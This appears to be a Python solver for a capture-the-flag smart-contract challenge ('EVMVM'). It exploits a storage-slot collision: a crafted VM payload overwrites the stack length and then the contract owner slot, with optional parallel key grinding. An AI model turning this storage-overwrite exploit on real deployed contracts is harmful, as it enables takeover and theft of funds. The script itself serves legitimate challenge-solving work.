#!/usr/bin/env python3
"""
EVMVM challenge solver.

Usage:
  python3 solve.py
  python3 solve.py [--grind N]
  python3 solve.py [--grind N] [--workers W]
  python3 solve.py <rpc_url> <private_key> <challenge_address> [--grind N]

Notes:
- Start an instance using the setup details recorded for the challenge.
- By default, tries the player account as VM user.
- If that address geometry does not allow slot-0 writes, optional --grind can search
  for another EOA key, fund it, and use it as the single VM user.
"""

from __future__ import annotations

import secrets
import sys
import multiprocessing as mp
import os
from dataclasses import dataclass
import warnings

from eth_account import Account
from eth_utils import keccak, to_checksum_address

try:
    from requests import RequestsDependencyWarning
    warnings.filterwarnings("ignore", category=RequestsDependencyWarning)
except Exception:
    pass

MAPPING_SLOT_USER_DATA = 3
MAX_MEM_LEN = (1 << 224) - 1
DEFAULT_RPC_URL = "http://localhost:8545"
DEFAULT_CHALLENGE_ADDRESS = "0x67f3f393260408e55644B357eaaAbbEd1891F68F"
PRIVATE_KEY_ENV_VAR = "CTF_PLAYER_PRIVATE_KEY"
RPC_URL_ENV_VAR = "CTF_RPC_URL"

CHALLENGE_ABI = [
    {
        "name": "PLAYER",
        "type": "function",
        "stateMutability": "view",
        "inputs": [],
        "outputs": [{"type": "address"}],
    },
    {
        "name": "evmvm",
        "type": "function",
        "stateMutability": "view",
        "inputs": [],
        "outputs": [{"type": "address"}],
    },
    {
        "name": "isSolved",
        "type": "function",
        "stateMutability": "view",
        "inputs": [],
        "outputs": [{"type": "bool"}],
    },
]

EVMVM_ABI = [
    {
        "name": "owner",
        "type": "function",
        "stateMutability": "view",
        "inputs": [],
        "outputs": [{"type": "address"}],
    },
    {
        "name": "MAX_MEM_LEN",
        "type": "function",
        "stateMutability": "view",
        "inputs": [],
        "outputs": [{"type": "uint256"}],
    },
    {
        "name": "total_users",
        "type": "function",
        "stateMutability": "view",
        "inputs": [],
        "outputs": [{"type": "uint256"}],
    },
    {
        "name": "is_initialised",
        "type": "function",
        "stateMutability": "view",
        "inputs": [{"name": "user", "type": "address"}],
        "outputs": [{"type": "bool"}],
    },
    {
        "name": "create_user",
        "type": "function",
        "stateMutability": "payable",
        "inputs": [],
        "outputs": [],
    },
    {
        "name": "run",
        "type": "function",
        "stateMutability": "nonpayable",
        "inputs": [{"name": "input", "type": "bytes"}],
        "outputs": [],
    },
]


@dataclass
class Candidate:
    key_hex: str
    address: str
    mem_to_stacklen_offset: int
    forged_stack_len: int


def u256(x: int) -> int:
    return x & ((1 << 256) - 1)


def addr_to_u256(addr: str) -> int:
    return int(addr, 16)


def mem_ds_for_user(user_addr: str) -> int:
    key = addr_to_u256(user_addr)
    base = int.from_bytes(
        keccak(key.to_bytes(32, "big") + MAPPING_SLOT_USER_DATA.to_bytes(32, "big")),
        "big",
    )
    mem_len_slot = u256(base + 2)
    return int.from_bytes(keccak(mem_len_slot.to_bytes(32, "big")), "big")


def user_slots(user_addr: str) -> tuple[int, int, int, int]:
    key = addr_to_u256(user_addr)
    base = int.from_bytes(
        keccak(key.to_bytes(32, "big") + MAPPING_SLOT_USER_DATA.to_bytes(32, "big")),
        "big",
    )
    stack_len_slot = u256(base + 1)
    mem_len_slot = u256(base + 2)
    ds_stack = int.from_bytes(keccak(stack_len_slot.to_bytes(32, "big")), "big")
    ds_mem = int.from_bytes(keccak(mem_len_slot.to_bytes(32, "big")), "big")
    return stack_len_slot, mem_len_slot, ds_stack, ds_mem


def candidate_from_key(key_hex: str) -> Candidate:
    acct = Account.from_key(key_hex)
    stack_len_slot, _, ds_stack, ds_mem = user_slots(acct.address)
    offset = u256(stack_len_slot - ds_mem)
    forged_stack_len = u256(-ds_stack)
    return Candidate(
        key_hex=key_hex,
        address=to_checksum_address(acct.address),
        mem_to_stacklen_offset=offset,
        forged_stack_len=forged_stack_len,
    )


def is_geometry_suitable(c: Candidate) -> bool:
    # _alloc enforces final len <= MAX_MEM_LEN and also no-overflow in ds_mem + len.
    # To write stack_len_slot via _write(ds_mem + p), we need:
    #   p = stack_len_slot - ds_mem (without wrap), p < len, len <= cap.
    # With len = p + 1 this becomes p + 1 <= cap.
    _, _, _, ds_mem = user_slots(c.address)
    cap = min(MAX_MEM_LEN, (1 << 256) - 1 - ds_mem)
    return c.mem_to_stacklen_offset + 1 <= cap


def op_push(x: int) -> bytes:
    return b"\x02" + x.to_bytes(32, "big")


def build_payload(player_addr: str, c: Candidate) -> bytes:
    alloc_len = c.mem_to_stacklen_offset + 1
    player_u = addr_to_u256(player_addr)
    # Program:
    #   PUSH alloc_len; ALLOC;
    #   PUSH forged_stack_len; PUSH mem_to_stacklen_offset; WRITE;   // overwrite stack.length
    #   PUSH player;                                                  // write to slot owner via stack ds + forged len
    return (
        op_push(alloc_len)
        + b"\x15"
        + op_push(c.forged_stack_len)
        + op_push(c.mem_to_stacklen_offset)
        + b"\x18"
        + op_push(player_u)
    )


def send_tx(w3: Web3, sender: Account, to: str, data: bytes, value: int = 0) -> str:
    tx = {
        "from": sender.address,
        "to": to_checksum_address(to),
        "nonce": w3.eth.get_transaction_count(sender.address),
        "value": value,
        "data": data,
        "gas": 3_000_000,
        "gasPrice": w3.eth.gas_price,
    }
    signed = sender.sign_transaction(tx)
    txh = w3.eth.send_raw_transaction(signed.raw_transaction)
    rcpt = w3.eth.wait_for_transaction_receipt(txh)
    if rcpt.status != 1:
        raise RuntimeError(f"reverted tx: {txh.hex()}")
    return txh.hex()


def transfer_eth(w3: Web3, sender: Account, to: str, amount_wei: int) -> str:
    tx = {
        "from": sender.address,
        "to": to_checksum_address(to),
        "nonce": w3.eth.get_transaction_count(sender.address),
        "value": amount_wei,
        "gas": 21_000,
        "gasPrice": w3.eth.gas_price,
    }
    signed = sender.sign_transaction(tx)
    txh = w3.eth.send_raw_transaction(signed.raw_transaction)
    rcpt = w3.eth.wait_for_transaction_receipt(txh)
    if rcpt.status != 1:
        raise RuntimeError(f"reverted transfer: {txh.hex()}")
    return txh.hex()


def parse_args(argv: list[str]) -> tuple[str, str, str, int, int]:
    rpc = os.environ.get(RPC_URL_ENV_VAR, DEFAULT_RPC_URL)
    priv = os.environ.get(PRIVATE_KEY_ENV_VAR)
    chall = DEFAULT_CHALLENGE_ADDRESS
    grind = 0
    workers = max((mp.cpu_count() or 1) - 1, 1)

    if len(argv) == 1 and priv:
        return rpc, priv, chall, grind, workers

    if len(argv) == 3 and argv[1] == "--grind" and priv:
        return rpc, priv, chall, int(argv[2]), workers

    if len(argv) == 5 and argv[1] == "--grind" and argv[3] == "--workers" and priv:
        return rpc, priv, chall, int(argv[2]), int(argv[4])

    if len(argv) == 4:
        return argv[1], argv[2], argv[3], grind, workers

    if len(argv) == 6 and argv[4] == "--grind":
        return argv[1], argv[2], argv[3], int(argv[5]), workers

    if len(argv) == 8 and argv[4] == "--grind" and argv[6] == "--workers":
        return argv[1], argv[2], argv[3], int(argv[5]), int(argv[7])

    print(
        f"{__doc__}\nEnvironment:\n"
        f"  {PRIVATE_KEY_ENV_VAR}=0x...  # required when private_key is omitted\n"
        f"  {RPC_URL_ENV_VAR}=http://... # optional override for the default RPC placeholder"
    )
    sys.exit(1)


def grind_worker(tries: int, out_q: mp.Queue, stop_evt: mp.Event, batch: int = 2000) -> None:
    checked = 0
    while checked < tries and not stop_evt.is_set():
        n = min(batch, tries - checked)
        for _ in range(n):
            k = "0x" + secrets.token_hex(32)
            c = candidate_from_key(k)
            if is_geometry_suitable(c):
                out_q.put(("found", c.key_hex, c.address, c.mem_to_stacklen_offset, c.forged_stack_len))
                stop_evt.set()
                return
        checked += n
        out_q.put(("progress", n))
    out_q.put(("done", checked))


def grind_candidate_parallel(max_tries: int, workers: int) -> Candidate | None:
    workers = max(workers, 1)
    per = max_tries // workers
    rem = max_tries % workers
    tries_per_worker = [per + (1 if i < rem else 0) for i in range(workers)]
    tries_per_worker = [t for t in tries_per_worker if t > 0]
    if not tries_per_worker:
        return None

    ctx = mp.get_context("spawn")
    out_q: mp.Queue = ctx.Queue()
    stop_evt: mp.Event = ctx.Event()
    procs: list[mp.Process] = []
    for t in tries_per_worker:
        p = ctx.Process(target=grind_worker, args=(t, out_q, stop_evt))
        p.start()
        procs.append(p)

    checked = 0
    found: Candidate | None = None
    target = sum(tries_per_worker)
    try:
        while checked < target and found is None:
            kind, *rest = out_q.get()
            if kind == "progress":
                checked += int(rest[0])
                if checked % 500000 < 2000:
                    print(f"    tried {checked}/{target} keys...")
            elif kind == "done":
                checked += int(rest[0])
            elif kind == "found":
                key_hex, addr, offset, forged_len = rest
                found = Candidate(
                    key_hex=key_hex,
                    address=addr,
                    mem_to_stacklen_offset=int(offset),
                    forged_stack_len=int(forged_len),
                )
                break
    finally:
        stop_evt.set()
        for p in procs:
            p.join(timeout=0.5)
            if p.is_alive():
                p.terminate()
        for p in procs:
            p.join()
    return found


def main() -> None:
    rpc_url, player_priv, challenge_addr, grind_count, workers = parse_args(sys.argv)

    from web3 import Web3

    w3 = Web3(Web3.HTTPProvider(rpc_url))
    if not w3.is_connected():
        raise RuntimeError("cannot connect to RPC")

    player_acct = Account.from_key(player_priv)
    player_addr = Web3.to_checksum_address(player_acct.address)

    challenge = w3.eth.contract(address=to_checksum_address(challenge_addr), abi=CHALLENGE_ABI)
    evmvm_addr = to_checksum_address(challenge.functions.evmvm().call())
    evmvm = w3.eth.contract(address=evmvm_addr, abi=EVMVM_ABI)

    chain_id = w3.eth.chain_id
    expected_player = to_checksum_address(challenge.functions.PLAYER().call())
    solved_before = challenge.functions.isSolved().call()

    print(f"[*] Connected chain_id={chain_id}")
    print(f"[*] Player key addr : {player_addr}")
    print(f"[*] Challenge PLAYER: {expected_player}")
    print(f"[*] EVMVM          : {evmvm_addr}")
    print(f"[*] Solved before  : {solved_before}")

    if solved_before:
        return

    if player_addr != expected_player:
        raise RuntimeError("provided private key does not match Challenge.PLAYER")

    print(f"[*] EVMVM owner before: {evmvm.functions.owner().call()}")
    print(f"[*] EVMVM total_users : {evmvm.functions.total_users().call()}")

    candidate = candidate_from_key(player_priv)
    print(f"[*] Player mem->stacklen offset = 0x{candidate.mem_to_stacklen_offset:064x}")
    print(f"[*] Player forged stack len    = 0x{candidate.forged_stack_len:064x}")

    if not is_geometry_suitable(candidate):
        print("[!] Player address geometry not directly solvable with stack-length pivot")

        if grind_count <= 0:
            print("[!] Re-run with --grind N to search for an alternative key (may take long).")
            sys.exit(2)

        print(f"[*] Grinding up to {grind_count} random keys with {workers} workers...")
        found = grind_candidate_parallel(grind_count, workers)

        if found is None:
            print("[!] No suitable key found in provided grind budget.")
            sys.exit(3)
        print(f"[+] Found suitable key: {found.address}")
        candidate = found

    # We can only create one user. Do not consume slot unless we're ready.
    if evmvm.functions.total_users().call() != 0:
        raise RuntimeError("total_users != 0; cannot create attacker user anymore")

    user_acct = Account.from_key(candidate.key_hex)
    user_addr = to_checksum_address(user_acct.address)

    if user_addr != player_addr:
        bal = w3.eth.get_balance(user_addr)
        if bal < 10**16:
            print(f"[*] Funding attacker user {user_addr}")
            transfer_eth(w3, player_acct, user_addr, 2 * 10**16)

    print(f"[*] Using VM user: {user_addr}")

    if not evmvm.functions.is_initialised(user_addr).call():
        data = evmvm.encode_abi("create_user", args=[])
        txh = send_tx(w3, user_acct, evmvm_addr, bytes.fromhex(data[2:]))
        print(f"[+] create_user tx: {txh}")

    payload = build_payload(player_addr, candidate)
    run_data = evmvm.encode_abi("run", args=[payload])
    txh = send_tx(w3, user_acct, evmvm_addr, bytes.fromhex(run_data[2:]))
    print(f"[+] run tx        : {txh}")

    owner_after = evmvm.functions.owner().call()
    solved_after = challenge.functions.isSolved().call()

    print(f"[*] EVMVM owner after: {owner_after}")
    print(f"[*] Solved after     : {solved_after}")

    if not solved_after:
        raise RuntimeError("exploit tx succeeded but challenge not solved")


if __name__ == "__main__":
    main()
